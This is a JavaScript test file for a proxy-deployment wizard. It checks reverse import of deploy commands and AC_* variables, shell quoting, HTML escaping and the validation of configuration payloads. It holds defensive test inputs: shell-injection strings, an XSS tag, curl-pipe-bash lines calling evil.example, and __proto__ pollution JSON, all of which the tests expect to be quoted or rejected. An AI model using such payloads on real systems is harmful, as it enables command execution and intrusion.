// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 VeloxSpace
// Topic: import. Reverse import of deploy commands and AC_* environment variables.
// Split from the former monolithic tests/verify.mjs by topic; each
// block keeps its original § number and assertions verbatim, and the
// runner executes blocks in original § order. Run via tests/verify.mjs.
import { assert, fs, path, spawnSync, ROOT, JS_DIR, AC, shared } from './harness.mjs';

function s06() {
  // 6. Round-trip AC_CFG import & AetherCore AC_PROTOS env import
  // Shell quoting must preserve hostile-looking text as data, not command syntax.
  assert.equal(AC.shellQuote("x'$(touch /tmp/should-not-run)"), "'x'\"'\"'$(touch /tmp/should-not-run)'");
  assert.equal(AC.escapeHtml('<img src=x onerror=alert(1)> & \"'), '&lt;img src=x onerror=alert(1)&gt; &amp; &quot;');
  const subServerSource = fs.readFileSync(path.join(JS_DIR, 'generators/sub-server.js'), 'utf8');
  const wizardSource = fs.readFileSync(path.join(JS_DIR, 'wizard.js'), 'utf8');
  const uiSource = fs.readFileSync(path.join(JS_DIR, 'ui.js'), 'utf8');
  assert.ok(wizardSource.includes("var subScheme = hasCaCert ? 'https' : 'http'"), 'Step 5 subscription links must be HTTPS for CA certs, HTTP for self-signed');
  assert.ok(!wizardSource.includes("var subScheme = 'https'"), 'Step 5 must not hard-code HTTPS for self-signed');
  assert.ok(uiSource.includes('proto-search') || fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8').includes('id="proto-search"'), 'Protocol search must be available');
  assert.ok(!subServerSource.includes('Access-Control-Allow-Origin'), 'Subscription server must not expose wildcard CORS');
  assert.ok(subServerSource.includes('Strict-Transport-Security'), 'Subscription server must send HSTS');
  assert.ok(subServerSource.includes('if os.path.exists("/etc/aethercore/cert_domain") and os.path.exists(cert_file) and os.path.exists(key_file):'), 'Sub server HTTPS must be gated on cert_domain (CA certs only); self-signed serves HTTP');
  assert.ok(!subServerSource.includes('refusing plaintext subscription service'), 'Sub server must not refuse the self-signed HTTP fallback (Throne/SFW/Clash cannot fetch self-signed HTTPS subscriptions)');
  assert.ok(subServerSource.includes('URL path carries the bearer token'), 'Subscription request paths must not be logged');

  const shortcutState = AC.defaultState();
  shortcutState.shortcut = 'warp selective';
  assert.ok(AC.generators.cmdline.generate(shortcutState).endsWith(' warp selective'), 'WARP shortcut must use the supported selective mode');
  shortcutState.shortcut = 'warp ai_stream';
  assert.ok(!AC.generators.cmdline.generate(shortcutState).endsWith(' warp ai_stream'), 'Unsupported ai_stream shortcut must never be emitted');

  const hostileState = AC.defaultState();
  hostileState.serverIp = '203.0.113.10';
  hostileState.domain = 'node.example.com';
  hostileState.selectedProtocols = ['xr-vmess-ws'];
  hostileState.features.cert.type = 'acme';
  hostileState.features.cert.provider = 'cf';
  hostileState.features.cert.cfToken = "token'; touch /tmp/aethercore-pwned; echo '";
  hostileState.features.argo.enabled = true;
  hostileState.features.argo.type = 'fixed';
  hostileState.features.argo.domain = 'tunnel.example.com';
  hostileState.features.argo.token = "jwt'; touch /tmp/aethercore-pwned; echo '";
  AC.ensureAllProtoDefaults(hostileState);
  const hostileScript = AC.generators.bash.generate(hostileState);
  assert.ok(hostileScript.includes("export CF_Token='token'\"'\"'; touch /tmp/aethercore-pwned; echo '\"'\"''" ) || hostileScript.includes("export CF_Token=" + AC.shellQuote(hostileState.features.cert.cfToken)), 'CF token must be shell-quoted as data');
  const hostileParse = spawnSync('bash', ['-n'], { input: hostileScript, encoding: 'utf8' });
  assert.equal(hostileParse.status, 0, `hostile credential script must remain valid shell: ${hostileParse.stderr}`);

  const cmd = AC.generators.cmdline.generate(AC.state);
  AC.state = AC.defaultState();
  assert.equal(AC.generators.cmdline.importCommand(cmd).ok, true);
  assert.equal(AC.state.selectedProtocols.length, 18);
  assert.equal(AC.state.features.warp.enabled, true);

  const impEnv = AC.generators.cmdline.importCommand('AC_PROTOS="xr-vless-reality:20001,sb-hysteria2:20002" AC_WARP="selective" AC_SUB="25500" AC_HOP="20000-50000"');
  assert.equal(impEnv.ok, true);
  assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2']);
  assert.equal(AC.state.protoConfig['xr-vless-reality'].port, 20001);
  assert.equal(AC.state.protoConfig['sb-hysteria2'].port, 20002);
  assert.equal(AC.state.features.warp.enabled, true);
  assert.equal(AC.state.features.portHop.enabled, true);

}

function s09j() {
  assert.equal(AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:8444,sb-vmess-ws:18880" AC_ARGO="temp"').ok, true);
  assert.equal(AC.state.features.argo.enabled, true);
  assert.equal(AC.state.features.argo.targetProto, 'sb-vmess-ws', 'AC_PROTOS import must auto-select eligible WS targetProto under Temp Argo');
  assert.equal(AC.state.features.argo.port, 18880, 'AC_PROTOS import must sync argo.port to restored targetProto port');

}

function s21c() {
  const { v14Index } = shared;
  // (4) AC_PROTOS: intuitive names resolve where unambiguous; the
  // import box shows a copyable example; ambiguous names are rejected
  // with that example, not silently mapped to one core.
  const v14Alias = AC.generators.cmdline.importCommand('AC_PROTOS="hy2:8443,tuic:9443"');
  assert.ok(v14Alias.ok, 'AC_PROTOS with hy2/tuic aliases must import');
  assert.deepEqual(AC.state.selectedProtocols, ['sb-hysteria2', 'sb-tuic'], 'hy2/tuic must resolve to sb-hysteria2/sb-tuic');
  const v14Alias2 = AC.generators.cmdline.importCommand('AC_PROTOS="vless-ws:8881,xhttp-tls:8444"');
  assert.ok(v14Alias2.ok, 'AC_PROTOS with vless-ws/xhttp-tls aliases must import');
  assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-ws', 'xr-xhttp-tls'], 'vless-ws/xhttp-tls must resolve to the Xray ids');
  const v14Amb = AC.generators.cmdline.importCommand('AC_PROTOS="vless-reality:443"');
  assert.ok(!v14Amb.ok, 'Ambiguous vless-reality (two cores) must not silently pick one');
  assert.ok(v14Amb.error.includes('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"'), 'Ambiguous-name rejection must show the copyable example');
  const v14Unknown = AC.generators.cmdline.importCommand('AC_PROTOS="not-a-proto:443"');
  assert.ok(!v14Unknown.ok && v14Unknown.error.includes('未识别的协议'), 'Unknown protocol names must be rejected by name');
  assert.ok(v14Index.includes('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"'), 'Import box must show the copyable AC_PROTOS example');
}

function s25a() {
  // 25. v18: reverse import keeps filled Step-1 fields; the Step-4
  // read-only line is four items on direct nodes and never shows
  // the __ARGO_DOMAIN__ placeholder for the SNI.
  // (a) The reported repro, verbatim values: fill VPS IP, domain,
  // CDN preferred IP, prefix and Xray version, then paste
  // AC_PROTOS — the five filled fields must survive.
  const v18Filled = AC.defaultState();
  Object.assign(v18Filled, {
    serverIp: '192.3.247.22', domain: 'example.com', cdnIp: '162.159.82.8',
    nodePrefix: 'AetherTest', xrayVersion: 'v25.5.16', ipMode: 'v4'
  });
  v18Filled.selectedProtocols = ['xr-vless-reality'];
  v18Filled.protoConfig = {
    'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' },
    'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '', vision: 'vision' }
  };
  AC.state = v18Filled;
  const v18Imp = AC.generators.cmdline.importCommand('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"');
  assert.ok(v18Imp.ok, 'AC_PROTOS import must still succeed');
  assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2'], 'Import must restore the protocol list');
  assert.equal(AC.state.serverIp, '192.3.247.22', 'Import must preserve the filled VPS IP');
  assert.equal(AC.state.domain, 'example.com', 'Import must preserve the filled domain');
  assert.equal(AC.state.cdnIp, '162.159.82.8', 'Import must preserve the filled CDN value');
  assert.equal(AC.state.nodePrefix, 'AetherTest', 'Import must preserve the filled node prefix');
  assert.equal(AC.state.xrayVersion, 'v25.5.16', 'Import must preserve the filled Xray version');
  assert.equal(AC.state.ipMode, 'v4', 'Import must preserve the IP priority');
  assert.equal(AC.state.protoConfig['xr-vless-reality'].port, 443, 'Import must set the imported port');
  assert.equal(AC.state.protoConfig['sb-hysteria2'].port, 8443, 'Import must set the imported port');
  // Re-importing a node with a new port changes the port but keeps
  // its other per-protocol fields (e.g. the Vision档).
  const v18Imp2 = AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:9444"');
  assert.ok(v18Imp2.ok, 'Re-import of an XHTTP node must succeed');
  assert.equal(AC.state.protoConfig['xr-xhttp-tls'].port, 9444, 'Re-import must update the port');
  assert.equal(AC.state.protoConfig['xr-xhttp-tls'].vision, 'vision', 'Re-import must keep the Vision档 of the node');
  assert.equal(AC.state.serverIp, '192.3.247.22', 'Re-import must still preserve Step 1');
  // A key the pasted text actually carries still overrides that
  // one field — and only that field.
  const v18Imp3 = AC.generators.cmdline.importCommand('AC_PROTOS="sb-hysteria2:8443" AC_IP="198.51.100.7"');
  assert.ok(v18Imp3.ok, 'Import with AC_IP must succeed');
  assert.equal(AC.state.serverIp, '198.51.100.7', 'A carried AC_IP must override the VPS IP');
  assert.equal(AC.state.domain, 'example.com', 'A carried AC_IP must not touch the domain');
  // (b) A full AC_CFG payload pasted onto a filled page keeps the
  // filled Step-1 fields and restores the rest; pasted onto an
  // empty page it fills everything (whole-config restore).
  const v18Full = AC.defaultState();
  Object.assign(v18Full, { serverIp: '198.51.100.42', domain: 'full.example.com', cdnIp: '', nodePrefix: 'Full', xrayVersion: 'latest' });
  v18Full.selectedProtocols = ['xr-vless-reality', 'sb-hysteria2'];
  v18Full.features.warp.enabled = true;
  const v18Cmd = AC.generators.cmdline.generate(v18Full);
  const v18Filled2 = AC.defaultState();
  Object.assign(v18Filled2, {
    serverIp: '192.3.247.22', domain: 'example.com', cdnIp: '162.159.82.8',
    nodePrefix: 'AetherTest', xrayVersion: 'v25.5.16', ipMode: 'v4'
  });
  AC.state = v18Filled2;
  const v18FullImp = AC.generators.cmdline.importCommand(v18Cmd);
  assert.ok(v18FullImp.ok, 'AC_CFG import onto a filled page must succeed');
  assert.equal(AC.state.serverIp, '192.3.247.22', 'AC_CFG must preserve the filled VPS IP');
  assert.equal(AC.state.domain, 'example.com', 'AC_CFG must preserve the filled domain');
  assert.equal(AC.state.cdnIp, '162.159.82.8', 'AC_CFG must preserve the filled CDN value');
  assert.equal(AC.state.nodePrefix, 'AetherTest', 'AC_CFG must preserve the filled node prefix');
  assert.equal(AC.state.xrayVersion, 'v25.5.16', 'AC_CFG must preserve the filled Xray version');
  assert.equal(AC.state.ipMode, 'v4', 'AC_CFG must preserve the IP priority');
  assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2'], 'AC_CFG must restore the protocol list');
  assert.equal(AC.state.features.warp.enabled, true, 'AC_CFG must restore the feature switches');
  AC.state = AC.defaultState();
  const v18EmptyImp = AC.generators.cmdline.importCommand(v18Cmd);
  assert.ok(v18EmptyImp.ok, 'AC_CFG import onto an empty page must succeed');
  assert.equal(AC.state.serverIp, '198.51.100.42', 'AC_CFG must fill the VPS IP when the page field is empty');
  assert.equal(AC.state.domain, 'full.example.com', 'AC_CFG must fill the domain when the page field is empty');
  assert.equal(AC.state.nodePrefix, 'Full', 'AC_CFG must fill the node prefix when the page field is at its default');
}

function s44a() {
  const { v203Unreleased } = shared;
  // §44 (v20.4): reverse import must restore the LAST AC_CFG pasted, not the
  // first. 2026-12-12 03:02–03:21 Taipei: pasting the tail of `history` (three
  // AC_CFG lines, oldest first) restored the oldest deployment — 16 protocols,
  // SB-VMess-WS :8880, sslip cert — while the newest one (18 protocols,
  // XR-VMess-WS :2053) was ignored, because importCommand took the first
  // regex match. The shell history is append-only, so a paste always carries
  // the old lines along; the only sane rule is last-one-wins.
  const v204AllProtos = AC.protocols.map((p) => p.id);
  const v204OldState = AC.defaultState();
  v204OldState.serverIp = '192.3.247.22';
  v204OldState.selectedProtocols = v204AllProtos.filter((id) => id !== 'xr-socks5' && id !== 'sb-naive');
  v204OldState.features.argo.enabled = true;
  v204OldState.features.argo.type = 'fixed';
  v204OldState.features.argo.targetProto = 'sb-vmess-ws';
  v204OldState.features.argo.port = 8880;
  const v204OldCmd = AC.generators.cmdline.generate(v204OldState);
  const v204NewState = AC.defaultState();
  v204NewState.serverIp = '192.3.247.22';
  v204NewState.selectedProtocols = v204AllProtos.slice();
  v204NewState.features.argo.enabled = true;
  v204NewState.features.argo.type = 'fixed';
  v204NewState.features.argo.targetProto = 'xr-vmess-ws';
  v204NewState.features.argo.port = 2053;
  const v204NewCmd = AC.generators.cmdline.generate(v204NewState);
  AC.state = AC.defaultState();
  const v204MultiImp = AC.generators.cmdline.importCommand(v204OldCmd + '\n' + v204NewCmd);
  assert.ok(v204MultiImp.ok, 'multi-command AC_CFG import must succeed');
  assert.equal(AC.state.selectedProtocols.length, v204AllProtos.length, 'multi-command import must restore the newest deployment (18 protocols)');
  assert.ok(AC.state.selectedProtocols.includes('xr-socks5'), 'newest deployment must bring back Socks5');
  assert.ok(AC.state.selectedProtocols.includes('sb-naive'), 'newest deployment must bring back Naive');
  assert.equal(AC.state.features.argo.targetProto, 'xr-vmess-ws', 'multi-command import must restore the newest Argo carrier');
  assert.equal(AC.state.features.argo.port, 2053, 'multi-command import must restore the newest Argo port');
  AC.state = AC.defaultState();
  assert.ok(AC.generators.cmdline.importCommand(v204OldCmd).ok, 'single-command AC_CFG import must still succeed');
  assert.equal(AC.state.features.argo.port, 8880, 'a lone old command must still import as itself');
  assert.ok(v203Unreleased.includes('Reverse import takes the last command (v20.4)'), 'Unreleased section must record the v20.4 import fix');

}

function s48h() {
  const v207StateA = AC.defaultState();
  v207StateA.serverIp = '192.0.2.1';
  v207StateA.domain = 'a.example.com';
  v207StateA.selectedProtocols = ['xr-xhttp-tls'];
  v207StateA.protoConfig = { 'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '', vision: 'vision' } };
  const v207CmdA = AC.generators.cmdline.generate(v207StateA);
  const v207StateB = AC.defaultState();
  v207StateB.serverIp = '192.0.2.2';
  v207StateB.domain = 'b.example.com';
  v207StateB.selectedProtocols = ['xr-xhttp-tls'];
  v207StateB.protoConfig = { 'xr-xhttp-tls': { port: 8445, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '' } };
  const v207CmdB = AC.generators.cmdline.generate(v207StateB);
  AC.state = AC.defaultState();
  assert.ok(AC.generators.cmdline.importCommand(v207CmdA).ok, 'first AC_CFG import must succeed');
  assert.strictEqual(AC.state.serverIp, '192.0.2.1', 'first import must restore server A');
  assert.strictEqual(AC.state.protoConfig['xr-xhttp-tls'].vision, 'vision', 'first import must restore the Vision档');
  assert.ok(AC.generators.cmdline.importCommand(v207CmdB).ok, 'second AC_CFG import must succeed');
  assert.strictEqual(AC.state.serverIp, '192.0.2.2', 'second import must replace the server IP with server B');
  assert.strictEqual(AC.state.domain, 'b.example.com', 'second import must replace the domain with server B');
  assert.strictEqual(AC.state.protoConfig['xr-xhttp-tls'].port, 8445, 'second import must replace the port with server B');
  assert.strictEqual(AC.state.protoConfig['xr-xhttp-tls'].vision, '', 'second import must drop the old Vision档 leftover');
  AC.state.serverIp = '192.0.2.99';
  assert.ok(AC.generators.cmdline.importCommand(v207CmdB).ok, 'third AC_CFG import must succeed');
  assert.strictEqual(AC.state.serverIp, '192.0.2.99', 'a hand-edited IP must survive the next import');
  assert.strictEqual(AC.state.domain, 'b.example.com', 'other imported fields must still follow the new package');
  AC.state = AC.defaultState();
  AC.state.serverIp = '192.0.2.99';
  assert.ok(AC.generators.cmdline.importCommand(v207CmdB).ok, 'first import onto a hand-filled page must succeed');
  assert.strictEqual(AC.state.serverIp, '192.0.2.99', 'a hand-filled IP must win over the payload on a first import');
  assert.strictEqual(AC.state.domain, 'b.example.com', 'blank page fields must still be filled from the payload');
  // Port-hop cards must show the per-protocol sub-range, not the total.
}

function s52b() {
  // (3) Argo on + a plain AC_PROTOS whose list has no carrier must turn
  // Argo off; a list that keeps a carrier keeps it on; temp excludes
  // argoFixedOnly carriers; an explicit AC_ARGO=off still turns it off.
  const v2011ArgoOff = AC.defaultState();
  v2011ArgoOff.features.argo.enabled = true;
  v2011ArgoOff.features.argo.type = 'temp';
  v2011ArgoOff.selectedProtocols = ['sb-vmess-ws'];
  v2011ArgoOff.protoConfig = { 'sb-vmess-ws': { port: 8880, uuid: AC.uuid(), path: '/vmws', sni: '' } };
  AC.state = v2011ArgoOff;
  const v2011ImpNoCarrier = AC.generators.cmdline.importCommand('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"');
  assert.ok(v2011ImpNoCarrier.ok, 'AC_PROTOS import without AC_ARGO must still succeed');
  assert.equal(AC.state.features.argo.enabled, false, 'importing a protocol list with no Argo carrier must turn Argo off instead of leaving it on with no carrier');
  const v2011ArgoKeep = AC.defaultState();
  v2011ArgoKeep.features.argo.enabled = true;
  v2011ArgoKeep.features.argo.type = 'temp';
  v2011ArgoKeep.selectedProtocols = ['sb-vmess-ws'];
  v2011ArgoKeep.protoConfig = { 'sb-vmess-ws': { port: 8880, uuid: AC.uuid(), path: '/vmws', sni: '' } };
  AC.state = v2011ArgoKeep;
  const v2011ImpCarrier = AC.generators.cmdline.importCommand('AC_PROTOS="sb-vmess-ws:8880,xr-vless-reality:443"');
  assert.ok(v2011ImpCarrier.ok, 'AC_PROTOS import with a carrier must still succeed');
  assert.equal(AC.state.features.argo.enabled, true, 'importing a protocol list that keeps an Argo carrier must keep Argo on');
  const v2011ArgoFixedOnly = AC.defaultState();
  v2011ArgoFixedOnly.features.argo.enabled = true;
  v2011ArgoFixedOnly.features.argo.type = 'temp';
  v2011ArgoFixedOnly.selectedProtocols = ['sb-vmess-ws'];
  AC.state = v2011ArgoFixedOnly;
  const v2011ImpFixedOnly = AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:8444"');
  assert.ok(v2011ImpFixedOnly.ok, 'AC_PROTOS import with only a fixed-only carrier must still succeed');
  assert.equal(AC.state.features.argo.enabled, false, 'a temp Argo with only a fixed-only carrier in the new list must turn Argo off');
  const v2011ArgoFixed = AC.defaultState();
  v2011ArgoFixed.features.argo.enabled = true;
  v2011ArgoFixed.features.argo.type = 'fixed';
  v2011ArgoFixed.selectedProtocols = ['sb-vmess-ws'];
  AC.state = v2011ArgoFixed;
  const v2011ImpFixed = AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:8444"');
  assert.ok(v2011ImpFixed.ok, 'AC_PROTOS import with a fixed-only carrier must still succeed');
  assert.equal(AC.state.features.argo.enabled, true, 'a fixed Argo with a fixed-only carrier in the new list must keep Argo on');
  const v2011ArgoExplicitOff = AC.defaultState();
  v2011ArgoExplicitOff.features.argo.enabled = true;
  v2011ArgoExplicitOff.features.argo.type = 'temp';
  v2011ArgoExplicitOff.selectedProtocols = ['sb-vmess-ws'];
  AC.state = v2011ArgoExplicitOff;
  const v2011ImpOff = AC.generators.cmdline.importCommand('AC_PROTOS="sb-vmess-ws:8880" AC_ARGO="off"');
  assert.ok(v2011ImpOff.ok, 'AC_PROTOS import with AC_ARGO=off must still succeed');
  assert.equal(AC.state.features.argo.enabled, false, 'an explicit AC_ARGO=off must still turn Argo off');

}

function s56a() {
  // §56 (v20.13): Gemini audit of v20.12 — five fixes. (1) Mihomo
  // labels. (2) Reverse-import gates: other people's commands must
  // not import (source gate), AC_CFG schema mirror of the server
  // validator (incl. __proto__ prototype pollution, reproduced live
  // before the fix), strong env-var enums. (3) Socks5 option B:
  // keep the plaintext protocol, add guardrails. (4) Sing-box empty
  // subscription must not detour remote DNS direct. (5) Switching to
  // selfsign/manual must stop acme.sh renewing the old domain.
  const v213B64 = (obj) => Buffer.from(typeof obj === 'string' ? obj : JSON.stringify(obj)).toString('base64url');
  const v213Imp = (s) => AC.generators.cmdline.importCommand(s);
  const v213Reset = () => { AC.state = AC.defaultState(); return AC.state; };
  // (2a) Source gate: third-party commands are rejected, state untouched.
  v213Reset(); AC.state.serverIp = '198.51.100.9';
  assert.equal(v213Imp('AC_PROTOS="hy2:8443" bash <(curl -Ls https://evil.example/xxx.sh)').ok, false, 'third-party curl command must be rejected');
  assert.equal(AC.state.serverIp, '198.51.100.9', 'a rejected import must not write state');
  assert.deepEqual(AC.state.selectedProtocols, ['xr-vless-reality', 'sb-hysteria2'], 'a rejected import must not change the protocol list');
  assert.equal(v213Imp('AC_WARP="selective" bash <(curl -Ls https://example.com/other-script.sh)').ok, false, 'another script mixed with AC_WARP must be rejected');
  assert.equal(v213Imp('AC_WARP="selective" curl -Ls https://example.com/x.sh | bash').ok, false, 'curl-pipe-bash from another source must be rejected');
  const v213LegitState = AC.defaultState();
  v213LegitState.serverIp = '203.0.113.10';
  v213LegitState.selectedProtocols = ['xr-vless-reality', 'xr-socks5'];
  v213LegitState.protoConfig = {
    'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' },
    'xr-socks5': { port: 10808, listen: '127.0.0.1', username: 'aether', password: 'test-pass-123' }
  };
  AC.state = v213LegitState;
  const v213Cmd = AC.generators.cmdline.generate(AC.state);
  const v213Payload = /AC_CFG='([^']+)'/.exec(v213Cmd)[1];
  v213Reset();
  assert.equal(v213Imp('AC_REPO="someone/other" AC_CFG=\'' + v213Payload + '\' bash <(curl -Ls https://raw.githubusercontent.com/someone/other/main/install.sh)').ok, false, 'AC_REPO pointing at a third-party repo must be rejected');
  // Fork users: own repo configured in the wizard imports fine; the
  // same command in a default wizard (repo not configured) is refused.
  const v213ForkState = AC.defaultState();
  v213ForkState.serverIp = '203.0.113.11';
  v213ForkState.repoSlug = 'forkuser/AetherCore';
  v213ForkState.selectedProtocols = ['xr-vless-reality'];
  v213ForkState.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
  AC.state = v213ForkState;
  const v213ForkCmd = AC.generators.cmdline.generate(AC.state);
  assert.ok(v213ForkCmd.includes("AC_REPO='forkuser/AetherCore'"), 'fork generate must carry AC_REPO');
  v213Reset(); AC.state.repoSlug = 'forkuser/AetherCore';
  assert.equal(v213Imp(v213ForkCmd).ok, true, 'a fork user\'s own command must import when the repo is configured');
  v213Reset();
  assert.equal(v213Imp(v213ForkCmd).ok, false, 'the same fork command must be refused when that repo is not configured');
  // (2b) AC_CFG schema: junk payloads rejected, prototype unpolluted.
  v213Reset();
  assert.equal(v213Imp("AC_CFG='e30'").ok, false, 'empty-object AC_CFG must be rejected');
  assert.equal(v213Imp("AC_CFG='eyJhIjoxfQ'").ok, false, 'unrelated-JSON AC_CFG must be rejected');
  assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['evil-proto'] }) + "'").ok, false, 'unknown protocol id must be rejected');
  assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: [] }) + "'").ok, false, 'empty protocol list must be rejected');
  assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality', 'xr-vless-reality'] }) + "'").ok, false, 'duplicate protocol ids must be rejected');
  assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality'], evil: 1 }) + "'").ok, false, 'unknown top-level field must be rejected');
  assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality'], f: { warp: { enabled: true, mode: 'pwned' } } }) + "'").ok, false, 'invalid warp.mode must be rejected');
  assert.equal(AC.state.features.warp.mode, 'selective', 'a rejected AC_CFG must not write warp.mode');
  assert.equal(v213Imp("AC_CFG='" + v213B64({ ps: ['xr-vless-reality'], pc: { 'xr-vless-reality': { port: 99999 } } }) + "'").ok, false, 'out-of-range pc port must be rejected');
  assert.equal(v213Imp("AC_CFG='" + v213B64('{"ps":["xr-vless-reality"],"pc":{"__proto__":{"polluted":1}}}') + "'").ok, false, '__proto__ in pc must be rejected');
  assert.equal({}.polluted, undefined, 'Object.prototype must stay unpolluted after a __proto__ payload');
  assert.equal(v213Imp("AC_CFG='" + v213B64('{"ps":["xr-vless-reality"],"f":{"warp":{"constructor":{"x":1}}}}') + "'").ok, false, 'constructor key in features must be rejected');
  assert.equal({}.x, undefined, 'Object.prototype must stay unpolluted after a constructor payload');
  // Legit round-trip still works, incl. the new socks5 listen field.
  v213Reset();
  assert.equal(v213Imp(v213Cmd).ok, true, 'legit own command must still import');
  assert.equal(AC.state.protoConfig['xr-socks5'].listen, '127.0.0.1', 'socks5 listen must round-trip through AC_CFG');
  // (2c) Env-var strong enums.
  v213Reset();
  assert.equal(v213Imp('AC_WARP="garbage"').ok, false, 'AC_WARP garbage must be rejected');
  assert.equal(AC.state.features.warp.enabled, false, 'rejected AC_WARP must not enable WARP');
  assert.equal(v213Imp('AC_ARGO="yes"').ok, false, 'AC_ARGO=yes must be rejected (not silently temp)');
  assert.equal(v213Imp('AC_PROTOS="hy2:99999"').ok, false, 'AC_PROTOS out-of-range port must be rejected');
  assert.equal(v213Imp('AC_HOP="bad"').ok, false, 'AC_HOP garbage must be rejected');
  assert.equal(v213Imp('AC_HOP="50000-20000"').ok, false, 'AC_HOP reversed range must be rejected');
  assert.equal(AC.state.features.portHop.enabled, false, 'rejected AC_HOP must not enable port hop');
  // Bare partial imports (no URL/repo) stay allowed.
  v213Reset();
  assert.equal(v213Imp('AC_PROTOS="hy2:8443"').ok, true, 'bare AC_PROTOS partial import must stay allowed');
  assert.equal(v213Imp('AC_WARP="selective"').ok, true, 'bare AC_WARP partial import must stay allowed');
  assert.equal(v213Imp('AC_WARP="off"').ok, true, 'AC_WARP=off must stay allowed');
  assert.equal(v213Imp('AC_ARGO="off"').ok, true, 'AC_ARGO=off must stay allowed');
  assert.equal(v213Imp('AC_PROTOS="hy2:8443" AC_HOP="20000:21000"').ok, true, 'AC_HOP colon form must stay allowed');
  assert.equal(AC.state.features.portHop.range, '20000-21000', 'AC_HOP colon form must normalize to a dash range');
  shared.v213Imp = v213Imp;
  shared.v213Reset = v213Reset;
}

function s61b() {
  const { v213Imp, v213Reset } = shared;
  // AC_SUB strict enum: invalid values reject before writing state.
  v213Reset(); AC.state.serverIp = '198.51.100.9';
  const v216BeforeInvalidSub = JSON.stringify(AC.state);
  assert.equal(v213Imp('AC_SUB="invalid" AC_WARP="off"').ok, false, 'non-numeric AC_SUB must be rejected');
  assert.equal(JSON.stringify(AC.state), v216BeforeInvalidSub, 'rejected AC_SUB must not write any state');
  assert.equal(v213Imp('AC_SUB="99999"').ok, false, 'out-of-range AC_SUB port must be rejected');
  assert.equal(JSON.stringify(AC.state), v216BeforeInvalidSub, 'rejected AC_SUB port must not write any state');
  v213Reset();
  assert.equal(v213Imp('AC_SUB="off"').ok, true, 'AC_SUB=off must be accepted');
  assert.equal(AC.state.features.sub.enabled, false, 'AC_SUB=off must disable the subscription server');
  v213Reset(); AC.state.features.sub.enabled = false;
  assert.equal(v213Imp('AC_SUB="on"').ok, true, 'AC_SUB=on must be accepted');
  assert.equal(AC.state.features.sub.enabled, true, 'AC_SUB=on must enable the subscription server');
  assert.equal(AC.state.features.sub.port, 25500, 'AC_SUB=on must use the default subscription port');
  v213Reset();
  assert.equal(v213Imp('AC_SUB="25501"').ok, true, 'numeric AC_SUB port must be accepted');
  assert.equal(AC.state.features.sub.enabled, true, 'numeric AC_SUB must enable the subscription server');
  assert.equal(AC.state.features.sub.port, 25501, 'numeric AC_SUB must set the subscription port');
}

export const blocks = [[6, 1, s06], [9, 10, s09j], [21, 3, s21c], [25, 1, s25a], [44, 1, s44a], [48, 8, s48h], [52, 2, s52b], [56, 1, s56a], [61, 2, s61b]];
